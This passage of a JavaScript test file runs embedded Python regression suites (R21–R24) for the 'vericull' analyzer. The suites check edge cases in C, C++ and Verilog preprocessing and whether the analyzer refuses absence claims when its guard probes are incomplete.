s2_dir = "#if 1 \\\\\\n  && __LINE__ == 2\\nint right_ln = 1;\\n#else\\nint wrong_ln = 1;\\n#endif\\n"
r2_dir_r = SEM.analyze_semantic(s2_dir, [{"needle": "right_ln", "must_be_absent": 0}], lang="c")
r2_dir_w = SEM.analyze_semantic(s2_dir, [{"needle": "wrong_ln", "must_be_absent": 0}], lang="c")
s2_sink = "void note(int);\\nint ok(int x){return x < 4;}\\nvoid f(int d){ int my\\\\\\nvar = 1; (void)myvar; if(!ok(d))return; note(d); }\\n"
r2_sink = cm(s2_sink, "d < __LINE__")
res["r21_m2_spliced_physical_line_exact"] = (
    r2_dir_r["all_claims_satisfied"] is True
    and r2_dir_w["all_claims_satisfied"] is False
    and r2_sink["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M3: Operand-boundary capture (#define LIM 2 == 1 -> (d == 2) == 1) refused despite root ==
s3_m3 = "#define LIM 2 == 1\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r21_m3_operand_boundary_check"] = (
    cm(s3_m3, "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M4: Single expansion of __COUNTER__ in claim probe (LIM == 0, NOT 6)
s4_bad = "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 6;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s4_ok  = "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r21_m4_counter_single_expansion"] = (
    cm(s4_bad, "d == LIM")["claim_results"][1]["matched_by"] == "none"
    and cm(s4_ok, "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M5: C++ implicit conversion operator int() (1) selected over explicit operator unsigned long long() (8)
s5_cpp = (
    "struct X { __attribute__((always_inline)) constexpr operator int() const { return 1; } "
    "__attribute__((always_inline)) explicit constexpr operator unsigned long long() const { return 8; } };\\n"
    "const X LIM{};\\nvoid note(int);\\n"
)
s5_bad = s5_cpp + "int ok(int x){return x < 8;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_ok  = s5_cpp + "int ok(int x){return x < 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r21_m5_cpp_implicit_conversion_exact"] = (
    cm(s5_bad, "d < LIM", lang="cpp")["claim_results"][1]["matched_by"] == "none"
    and cm(s5_ok, "d < LIM", lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M6: Unrelated dead function with 1/0 does NOT break valid guard probe for d < LIM
s6_dead = "#define LIM 8\\nvoid dead(void){ int z = 1 / 0; (void)z; }\\nvoid note(int);\\nint ok(int x){return x < 8;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r6_dead = cm(s6_dead, "d < LIM")
res["r21_m6_dead_div0_no_false_absence"] = (
    r6_dead["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r6_dead["all_claims_satisfied"] is False
)

# M7: Block comment AND newline between poisoned function-like macro name and ( still blank discarded args
v7_cmt = BT + "define F(a) 0\\nmodule m; wire x = " + BT + "F /* c */ (CMT_DISCARDED); endmodule\\n"
v7_nl  = BT + "define F(a) 0\\nmodule m; wire x = " + BT + "F\\n(NL_DISCARDED); endmodule\\n"
r7_cmt = SEM.analyze_semantic(v7_cmt, [{"needle": "CMT_DISCARDED", "must_be_absent": 0}], lang="verilog")
r7_nl  = SEM.analyze_semantic(v7_nl, [{"needle": "NL_DISCARDED", "must_be_absent": 0}], lang="verilog")
res["r21_m7_verilog_comment_and_newline_before_paren"] = (
    r7_cmt["all_claims_satisfied"] is False
    and r7_cmt["claim_results"][0]["matched_by"] == "none"
    and r7_nl["all_claims_satisfied"] is False
    and r7_nl["claim_results"][0]["matched_by"] == "none"
)

# M8: Macro defined inside uncertain conditional (__ICARUS__) remains tainted past endif
v8_taint = (
    BT + "ifdef __ICARUS__\\n" + BT + "define V 1\\n" + BT + "else\\n" + BT + "define V 2\\n" + BT + "endif\\n"
    "module m; wire x = " + BT + "V; endmodule\\n"
)
r8_taint = SEM.analyze_semantic(v8_taint, [{"needle": "x = 2", "must_be_absent": 0}], lang="verilog")
res["r21_m8_verilog_uncertain_macro_persists_past_endif"] = (
    r8_taint["all_claims_satisfied"] is False
    and r8_taint["claim_results"][0]["matched_by"] == "none"
)

# M9: undefineall clears previously defined macros
v9_ua = (
    BT + "define A 1\\n" + BT + "undefineall\\n"
    + BT + "ifdef A\\nmodule still_def; endmodule\\n" + BT + "else\\nmodule cleared_ok; endmodule\\n" + BT + "endif\\n"
)
r9_sd = SEM.analyze_semantic(v9_ua, [{"needle": "still_def", "must_be_absent": 0}], lang="verilog")
r9_cl = SEM.analyze_semantic(v9_ua, [{"needle": "cleared_ok", "must_be_absent": 0}], lang="verilog")
res["r21_m9_verilog_undefineall"] = (
    r9_sd["all_claims_satisfied"] is False
    and r9_cl["all_claims_satisfied"] is True
)

# M10: Lowercase verilator predefined macro marks branch uncertain (refuses false arm)
v10_vl = BT + "ifdef verilator\\nmodule vl_arm; endmodule\\n" + BT + "else\\nmodule non_vl_arm; endmodule\\n" + BT + "endif\\n"
r10_vl = SEM.analyze_semantic(v10_vl, [{"needle": "non_vl_arm", "must_be_absent": 0}], lang="verilog")
res["r21_m10_verilog_lowercase_verilator"] = (
    r10_vl["all_claims_satisfied"] is False
    and r10_vl["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
)

print(json.dumps(res))
`));
  const expectedR21Keys = [
    "r21_m1_stage2_no_trigraph_reconvert",
    "r21_m2_spliced_physical_line_exact",
    "r21_m3_operand_boundary_check",
    "r21_m4_counter_single_expansion",
    "r21_m5_cpp_implicit_conversion_exact",
    "r21_m6_dead_div0_no_false_absence",
    "r21_m7_verilog_comment_and_newline_before_paren",
    "r21_m8_verilog_uncertain_macro_persists_past_endif",
    "r21_m9_verilog_undefineall",
    "r21_m10_verilog_lowercase_verilator",
  ];
  for (const k of expectedR21Keys) {
    assert.equal(out[k], true, `R21 regression failed: ${k}`);
  }
});

test("Phase 18 Review R22 regression suite (R22-M1..M11 single-eval, counter isolation, fail-closed probes & Verilog)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Stateful operand (++i) evaluated ONCE (d == 1 credited; d == 2 rejected)
s1_ok  = "#define LIM (++i)\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){int i = 0; if(!ok(d))return; note(d);}\\n"
s1_bad = "#define LIM (++i)\\nvoid note(int);\\nint ok(int x){return x == 2;}\\nvoid f(int d){int i = 0; if(!ok(d))return; note(d);}\\n"
res["r22_m1_stateful_operand_single_eval"] = (
    cm(s1_ok, "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s1_bad, "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M2: Multi-sink __COUNTER__ probed independently per sink (both sinks see 0!)
s2_two = (
    "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 0;}\\n"
    "void f1(int d){if(!ok(d))return; note(d);}\\n"
    "void f2(int d){if(!ok(d))return; note(d);}\\n"
)
res["r22_m2_counter_per_sink_isolation"] = (
    cm(s2_two, "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M3: Post-sink _Static_assert(__COUNTER__ == 0) credits valid probe AND in-function _Static_assert refuses absence (NEVER certifies absent!)
s3_post = (
    "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 0;}\\n"
    "void f(int d){if(!ok(d))return; note(d);}\\n"
    '_Static_assert(__COUNTER__ == 0, "");\\n'
)
s3_in_fn = (
    "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 0;}\\n"
    'void f(int d){if(!ok(d))return; note(d); _Static_assert(__COUNTER__ == 0, "");}\\n'
)
r3_post = cm(s3_post, "d == LIM")
r3_in_fn = cm(s3_in_fn, "d == LIM")
res["r22_m3_stage2a_failure_never_certifies_absence"] = (
    r3_post["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_in_fn["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and r3_in_fn["claim_results"][1]["passed"] is False
)

# M4 (updated per R23-M3): noinline conversions (constexpr or not) emit undecoded register -> ALWAYS refuse absence (never certify absent or switch to constexpr context!)
s4_ce_ok = (
    "struct X { __attribute__((noinline)) constexpr operator int() const { return 1; } };\\n"
    "const X LIM{};\\nvoid note(int);\\nint ok(int x){return x == 1;}\\n"
    "void f(int d){if(!ok(d))return; note(d);}\\n"
)
s4_rt_noinline = (
    "struct X { __attribute__((noinline)) operator int() const { return 1; } };\\n"
    "const X LIM{};\\nvoid note(int);\\nint ok(int x){return x == 1;}\\n"
    "void f(int d){if(!ok(d))return; note(d);}\\n"
)
r4_ce_ok = cm(s4_ce_ok, "d == LIM", lang="cpp")
r4_rt = cm(s4_rt_noinline, "d == LIM", lang="cpp")
res["r22_m4_noinline_constexpr_and_undecoded_refusal"] = (
    r4_ce_ok["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and r4_ce_ok["claim_results"][1]["passed"] is False
    and r4_rt["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and r4_rt["claim_results"][1]["passed"] is False
)

# M5: Splice before ( preserves stringification spelling STR(a\\n(b)) == "a(b)" (sizeof == 5, NOT 6)
s5_str_ok = (
    "#define STR_(x) #x\\n#define STR(x) STR_(x)\\n"
    "#define LIM ((int)sizeof(STR(a\\\\\\n(b))))\\n"
    "void note(int);\\nint ok(int x){return x == 5;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
)
s5_str_bad = (
    "#define STR_(x) #x\\n#define STR(x) STR_(x)\\n"
    "#define LIM ((int)sizeof(STR(a\\\\\\n(b))))\\n"
    "void note(int);\\nint ok(int x){return x == 6;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
)
res["r22_m5_splice_before_paren_stringification"] = (
    cm(s5_str_ok, "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s5_str_bad, "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M6: Quoted "__FILE__" on same logical line as split identifier preserves exact __LINE__ == 4
s6_qfile = (
    "void note(int);\\nint ok(int x){return x == 4;}\\n"
    'void f(int d){ const char *s = "__FILE__"; int my\\\\\\n'
    "var = 1; (void)s; (void)myvar; if(!ok(d))return; note(d); }\\n"
)
res["r22_m6_quoted_file_preserves_line_number"] = (
    cm(s6_qfile, "d == __LINE__")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M7: Object-like alias to function-like macro blanks discarded call-site arguments
v7_alias = BT + "define F(x) 0\\n" + BT + "define A " + BT + "F\\nmodule m; int x = " + BT + "A(DISCARDED_ALIAS_ARG); endmodule\\n"
v7_chain = BT + "define A " + BT + "B\\n" + BT + "define B " + BT + "F\\n" + BT + "define F(x) 0\\nmodule m; int x = " + BT + "A(DISCARDED_CHAIN_ARG); endmodule\\n"
r7_a = SEM.analyze_semantic(v7_alias, [{"needle": "DISCARDED_ALIAS_ARG", "must_be_absent": 0}], lang="verilog")
r7_c = SEM.analyze_semantic(v7_chain, [{"needle": "DISCARDED_CHAIN_ARG", "must_be_absent": 0}], lang="verilog")
res["r22_m7_verilog_fn_macro_alias_blanks_args"] = (
    r7_a["all_claims_satisfied"] is False
    and r7_a["claim_results"][0]["matched_by"] == "none"
    and r7_c["all_claims_satisfied"] is False
    and r7_c["claim_results"][0]["matched_by"] == "none"
)

# M8: Backslash-continued string with ) on second line inside discarded macro arg stays blanked
v8_cstr = (
    BT + "define F(x) 0\\n"
    'module m; int x = ' + BT + 'F("line1\\\\\\n) STILL_IN_STRING_DISCARDED"); endmodule\\n'
)
r8_c = SEM.analyze_semantic(v8_cstr, [{"needle": "STILL_IN_STRING_DISCARDED", "must_be_absent": 0}], lang="verilog")
res["r22_m8_verilog_continued_string_paren_in_macro_arg"] = (
    r8_c["all_claims_satisfied"] is False
    and r8_c["claim_results"][0]["matched_by"] == "none"
)

# M9: No-argument directive celldefine (and operand directive default_nettype) preserve same-line module
v9_cell = BT + "celldefine module kept_after_cell; endmodule\\n"
v9_dnet = BT + "default_nettype none module kept_after_dnet; endmodule\\n"
r9_cell_pos = SEM.analyze_semantic(v9_cell, [{"needle": "kept_after_cell", "must_be_absent": 0}], lang="verilog")
r9_cell_neg = SEM.analyze_semantic(v9_cell, [{"needle": "kept_after_cell", "must_be_absent": 1}], lang="verilog")
r9_dnet_pos = SEM.analyze_semantic(v9_dnet, [{"needle": "kept_after_dnet", "must_be_absent": 0}], lang="verilog")
res["r22_m9_verilog_noarg_and_arg_dir_preserve_sameline"] = (
    r9_cell_pos["all_claims_satisfied"] is True
    and r9_cell_neg["all_claims_satisfied"] is False
    and r9_dnet_pos["all_claims_satisfied"] is True
)

# M10: Dollar sign ($) in Verilog macro names works uniformly in define, ifdef, and invocation
v10_dol = (
    BT + "define SIZE$X 8'h5a\\n"
    + BT + "ifdef SIZE$X\\nmodule m_def; wire [7:0] y = " + BT + "SIZE$X; endmodule\\n"
    + BT + "else\\nmodule m_undef; endmodule\\n" + BT + "endif\\n"
)
r10_d = SEM.analyze_semantic(v10_dol, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")
r10_u = SEM.analyze_semantic(v10_dol, [{"needle": "m_undef", "must_be_absent": 0}], lang="verilog")
res["r22_m10_verilog_dollar_macro_ident"] = (
    r10_d["all_claims_satisfied"] is True
    and r10_u["all_claims_satisfied"] is False
)

# M11: Verilator predefined macro verilator3 (and any untouched external macro) marks conditional uncertain
v11_v3 = BT + "ifdef verilator3\\nmodule v3_arm; endmodule\\n" + BT + "else\\nmodule non_v3_arm; endmodule\\n" + BT + "endif\\n"
v11_ext = BT + "ifdef CUSTOM_EXT_FLAG\\nmodule ext_arm; endmodule\\n" + BT + "else\\nmodule non_ext_arm; endmodule\\n" + BT + "endif\\n"
r11_v3 = SEM.analyze_semantic(v11_v3, [{"needle": "non_v3_arm", "must_be_absent": 0}], lang="verilog")
r11_ext = SEM.analyze_semantic(v11_ext, [{"needle": "non_ext_arm", "must_be_absent": 0}], lang="verilog")
res["r22_m11_verilog_verilator3_and_untouched_macro_uncertain"] = (
    r11_v3["all_claims_satisfied"] is False
    and r11_v3["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
    and r11_ext["all_claims_satisfied"] is False
    and r11_ext["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
)

print(json.dumps(res))
`));
  const expectedR22Keys = [
    "r22_m1_stateful_operand_single_eval",
    "r22_m2_counter_per_sink_isolation",
    "r22_m3_stage2a_failure_never_certifies_absence",
    "r22_m4_noinline_constexpr_and_undecoded_refusal",
    "r22_m5_splice_before_paren_stringification",
    "r22_m6_quoted_file_preserves_line_number",
    "r22_m7_verilog_fn_macro_alias_blanks_args",
    "r22_m8_verilog_continued_string_paren_in_macro_arg",
    "r22_m9_verilog_noarg_and_arg_dir_preserve_sameline",
    "r22_m10_verilog_dollar_macro_ident",
    "r22_m11_verilog_verilator3_and_untouched_macro_uncertain",
  ];
  for (const k of expectedR22Keys) {
    assert.equal(out[k], true, `R22 regression failed: ${k}`);
  }
});

test("Phase 18 Review R23 regression suite (R23-M1..M10, R23-L1 isolation, probe tags, clause identity & Verilog)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Token-pasted CAT(__COUNT,ER__) still gets per-sink isolation (both sinks see 0!)
s1_paste = (
    "#define CAT_(a,b) a##b\\n#define CAT(a,b) CAT_(a,b)\\n"
    "#define LIM CAT(__COUNT,ER__)\\nvoid note(int);\\nint ok(int x){return x == 0;}\\n"
    "void f1(int d){if(!ok(d))return; note(d);}\\n"
    "void f2(int d){if(!ok(d))return; note(d);}\\n"
)
res["r23_m1_token_pasted_counter_per_sink_isolation"] = (
    cm(s1_paste, "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M2: Same-line original-code error after sink (undeclared k1 from counter shift) refuses absence via <vc_probe> tag!
s2_sameline = (
    "#define CAT_(a,b) a##b\\n#define CAT(a,b) CAT_(a,b)\\n"
    "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 0;}\\n"
    "void f(int d){ int k0 = 1; if(!ok(d))return; note(d); (void)CAT(k,__COUNTER__); }\\n"
)
r2_sl = cm(s2_sameline, "d == LIM")
res["r23_m2_sameline_instrumentation_error_refuses_absence"] = (
    r2_sl["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and r2_sl["claim_results"][1]["passed"] is False
)

# M3: __builtin_is_constant_evaluated() conversion: always_inline measures runtime 1 (not 2); noinline refuses both!
s3_ai = (
    "struct X { __attribute__((always_inline)) constexpr operator int() const { return __builtin_is_constant_evaluated() ? 2 : 1; } };\\n"
    "const X LIM{};\\nvoid note(int);\\n"
)
s3_ni = (
    "struct X { __attribute__((noinline)) constexpr operator int() const { return __builtin_is_constant_evaluated() ? 2 : 1; } };\\n"
    "const X LIM{};\\nvoid note(int);\\n"
)
r3_ai_1 = cm(s3_ai + "int ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM", lang="cpp")
r3_ai_2 = cm(s3_ai + "int ok(int x){return x == 2;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM", lang="cpp")
r3_ni_2 = cm(s3_ni + "int ok(int x){return x == 2;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM", lang="cpp")
r3_ni_1 = cm(s3_ni + "int ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM", lang="cpp")
res["r23_m3_no_constexpr_context_divergence"] = (
    r3_ai_1["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_ai_2["claim_results"][1]["matched_by"] == "none"
    and r3_ni_2["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and r3_ni_1["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
)

# M4: Claim- and clause-indexed probe values: d >= LIM && d == LIM never overwrites d == LIM regardless of order!
s4_ord1 = "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r4_a = SEM.analyze_semantic(s4_ord1, [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d == LIM", "must_be_absent": 1}, {"needle": "d >= LIM && d == LIM", "must_be_absent": 1}], lang="c")
r4_b = SEM.analyze_semantic(s4_ord1, [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= LIM && d == LIM", "must_be_absent": 1}, {"needle": "d == LIM", "must_be_absent": 1}], lang="c")
res["r23_m4_claim_and_clause_identity_no_overwrite"] = (
    r4_a["claim_results"][1]["matched_by"] == "none"
    and r4_b["claim_results"][2]["matched_by"] == "none"
)

# M5: Equivalent claim spellings (trailing space / comment) inherit incomplete_guard_probe_refused!
s5_eq = (
    "#define LIM __COUNTER__\\nvoid note(int);\\nint ok(int x){return x == 0;}\\n"
    'void f(int d){if(!ok(d))return; note(d); _Static_assert(__COUNTER__ == 0, "");}\\n'
)
r5_eq = SEM.analyze_semantic(
    s5_eq,
    [
        {"needle": "note(d);", "must_be_absent": 0},
        {"needle": "d == LIM", "must_be_absent": 1},
        {"needle": "d == LIM ", "must_be_absent": 1},
        {"needle": "d == LIM /* c */", "must_be_absent": 1},
    ],
    lang="c",
)
res["r23_m5_equivalent_spellings_inherit_probe_failure"] = (
    r5_eq["claim_results"][1]["matched_by"] == "incomplete_guard_probe_refused"
    and r5_eq["claim_results"][2]["matched_by"] == "incomplete_guard_probe_refused"
    and r5_eq["claim_results"][3]["matched_by"] == "incomplete_guard_probe_refused"
)

# M6: Spliced my\\n__FILE__(b) under stringification has exact size 14 (NOT 15)!
s6_m6_ok = (
    "#define STR_(x) #x\\n#define STR(x) STR_(x)\\n"
    "#define LIM ((int)sizeof(STR(my\\\\\\n__FILE__(b))))\\n"
    "void note(int);\\nint ok(int x){return x == 14;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
)
s6_m6_bad = (
    "#define STR_(x) #x\\n#define STR(x) STR_(x)\\n"
    "#define LIM ((int)sizeof(STR(my\\\\\\n__FILE__(b))))\\n"
    "void note(int);\\nint ok(int x){return x == 15;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
)
res["r23_m6_spliced_my_file_stringification_size_14"] = (
    cm(s6_m6_ok, "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s6_m6_bad, "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M7: Depth-limited alias chain (>32 hops) ending in function-like macro still blanks discarded args!
v7_lines = [BT + "define F(x) 0", BT + "define A36 " + BT + "F"]
for _i in range(35, -1, -1):
    v7_lines.append(BT + f"define A{_i} " + BT + f"A{_i+1}")
v7_lines.append("module m; int x = " + BT + "A0(DEEP_DISCARDED_ARG); endmodule")
r7_deep = SEM.analyze_semantic("\\n".join(v7_lines) + "\\n", [{"needle": "DEEP_DISCARDED_ARG", "must_be_absent": 0}], lang="verilog")
res["r23_m7_verilog_depth_limited_alias_blanks_args"] = (
    r7_deep["all_claims_satisfied"] is False
    and r7_deep["claim_results"][0]["matched_by"] == "none"
)

# M8: After continued string inside discarded macro arg closes, following macro Z expands cleanly (no stale in_str_state)!
v8_post = (
    BT + "define F(x) 0\\n" + BT + "define Z 42\\n"
    'module m; int x = ' + BT + 'F("line1\\\\\\n") + ' + BT + "Z; endmodule\\n"
)
r8_42 = SEM.analyze_semantic(v8_post, [{"needle": "42", "must_be_absent": 0}], lang="verilog")
r8_zlit = SEM.analyze_semantic(v8_post, [{"needle": BT + "Z", "must_be_absent": 0}], lang="verilog")
res["r23_m8_verilog_post_continued_string_macro_expands"] = (
    r8_42["all_claims_satisfied"] is True
    and r8_zlit["all_claims_satisfied"] is False
)

# M9: Macro-valued default_nettype operand preserves same-line module kept!
v9_mnet = BT + "define NET wire\\n" + BT + "default_nettype " + BT + "NET module kept_after_macro_net; endmodule\\n"
r9_pos = SEM.analyze_semantic(v9_mnet, [{"needle": "kept_after_macro_net", "must_be_absent": 0}], lang="verilog")
r9_neg = SEM.analyze_semantic(v9_mnet, [{"needle": "kept_after_macro_net", "must_be_absent": 1}], lang="verilog")
res["r23_m9_verilog_macro_operand_default_nettype"] = (
    r9_pos["all_claims_satisfied"] is True
    and r9_neg["all_claims_satisfied"] is False
)

# M10: Untouched external macro invocation (EXT) refuses absence certification (may expand via -DEXT=1987)!
v10_ext = "module m; int x = " + BT + "EXT; endmodule\\n"
r10_ext = SEM.analyze_semantic(v10_ext, [{"needle": "1987", "must_be_absent": 1}], lang="verilog")
res["r23_m10_verilog_external_macro_invocation_refuses_absence"] = (
    r10_ext["all_claims_satisfied"] is False
    and r10_ext["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
)

# L1: Unreachable elsif with external macro does NOT taint already-selected ifdef FIRST arm!
vL1_ok = (
    BT + "define FIRST 1\\n"
    + BT + "ifdef FIRST\\nmodule selected_ok; endmodule\\n"
    + BT + "elsif SOME_EXT_FLAG\\nmodule dead_arm; endmodule\\n"
    + BT + "endif\\n"
)
rL1 = SEM.analyze_semantic(vL1_ok, [{"needle": "selected_ok", "must_be_absent": 0}], lang="verilog")
res["r23_l1_verilog_unreachable_elsif_no_false_refusal"] = (
    rL1["all_claims_satisfied"] is True
    and rL1["claim_results"][0]["matched_by"] == "literal_active"
)

print(json.dumps(res))
`));
  const expectedR23Keys = [
    "r23_m1_token_pasted_counter_per_sink_isolation",
    "r23_m2_sameline_instrumentation_error_refuses_absence",
    "r23_m3_no_constexpr_context_divergence",
    "r23_m4_claim_and_clause_identity_no_overwrite",
    "r23_m5_equivalent_spellings_inherit_probe_failure",
    "r23_m6_spliced_my_file_stringification_size_14",
    "r23_m7_verilog_depth_limited_alias_blanks_args",
    "r23_m8_verilog_post_continued_string_macro_expands",
    "r23_m9_verilog_macro_operand_default_nettype",
    "r23_m10_verilog_external_macro_invocation_refuses_absence",
    "r23_l1_verilog_unreachable_elsif_no_false_refusal",
  ];
  for (const k of expectedR23Keys) {
    assert.equal(out[k], true, `R23 regression failed: ${k}`);
  }
});

test("Phase 18 Review R24 regression suite (R24-M1..M11, R24-L1..L2 single-pass Clang & 3-valued Verilog)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Character literal inside claim needle (d == ('x' + 1) == 121, NOT 1!)
s1_ok  = "void note(int);\\nint ok(int x){return x == 121;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s1_bad = "void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r24_m1_char_literal_in_claim"] = (
    cm(s1_ok, "d == ('x' + 1)")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s1_bad, "d == ('x' + 1)")["claim_results"][1]["matched_by"] == "none"
)

# M2: Host-builtin spelling inside pp-number (STR(1__FILE__) has size 10, NOT 3!)
s2_base = "#define STR_(x) #x\\n#define STR(x) STR_(x)\\n#define LIM ((int)sizeof(STR(1__FILE__)))\\nvoid note(int);\\n"
res["r24_m2_pp_number_host_builtin_preserved"] = (
    cm(s2_base + "int ok(int x){return x == 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s2_base + "int ok(int x){return x == 3;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M3: Phase-2 splice inside escaped-quote string ("a\\\\\\n\\"__FILE__") has size 11, NOT 4!
s3_base = '#define LIM ((int)sizeof("a\\\\\\\\\\n\\"__FILE__"))\\nvoid note(int);\\n'
res["r24_m3_splice_before_quote_escape"] = (
    cm(s3_base + "int ok(int x){return x == 11;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s3_base + "int ok(int x){return x == 4;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M4: __builtin_COLUMN() at col 26 preserved by direct single-pass frontend (NOT drifted to 12!)
s4_base = "enum {               C = __builtin_COLUMN() };\\nvoid note(int);\\n"
res["r24_m4_builtin_column_preserved"] = (
    cm(s4_base + "int ok(int x){return x == 26;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == C")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s4_base + "int ok(int x){return x == 12;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d == C")["claim_results"][1]["matched_by"] == "none"
)

# M5: #ifdef __OPTIMIZE__ / __builtin_constant_p(k) measures 0 (matching both -O0 and -O1, NEVER hybrid 1!)
s5_base = "#ifdef __OPTIMIZE__\\n#define LIM 0\\n#else\\n#define LIM __builtin_constant_p(k)\\n#endif\\nvoid note(int);\\n"
res["r24_m5_no_o0_o1_hybrid_constant_p_drift"] = (
    cm(s5_base + "int ok(int x){return x == 0;}\\nvoid f(int d){int k = 1; if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s5_base + "int ok(int x){return x == 1;}\\nvoid f(int d){int k = 1; if(!ok(d))return; note(d);}\\n", "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# L1: Unrelated string literal "__vc_claim_ast(0, 0)" does NOT redirect diagnostic tagging!
sL1 = 'void note(int);\\nint ok(int x){return x == 1;}\\nvoid f(int d){ const char *s = "__vc_claim_ast(0, 0)"; (void)s; if(!ok(d))return; note(d); }\\n'
rL1 = cm(sL1, "d == UNDECLARED_XYZ")
res["r24_l1_string_literal_no_diag_tag_hijack"] = (
    rL1["claim_results"][1]["matched_by"] == "none"
    and rL1["claim_results"][1]["passed"] is True
)

# M6: Depth-32 chain A0..A31 -> EXT refuses absence for 1987!
v6_lines = [BT + "define A31 " + BT + "EXT"]
for _i in range(30, -1, -1):
    v6_lines.append(BT + f"define A{_i} " + BT + f"A{_i+1}")
v6_lines.append("module m; int x = " + BT + "A0; endmodule")
r6 = SEM.analyze_semantic("\\n".join(v6_lines) + "\\n", [{"needle": "1987", "must_be_absent": 1}], lang="verilog")
res["r24_m6_verilog_depth32_external_leaf_refuses_absence"] = (
    r6["all_claims_satisfied"] is False
    and r6["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
)

# M7: Directive operand macro expansion: function-like NET(DISCARD) blanks arg; object-like NET="wire module kept; endmodule" preserves kept!
v7_fn = BT + "define NET(x) wire\\n" + BT + "default_nettype " + BT + "NET(DISCARD_DIR_ARG)\\nmodule m; endmodule\\n"
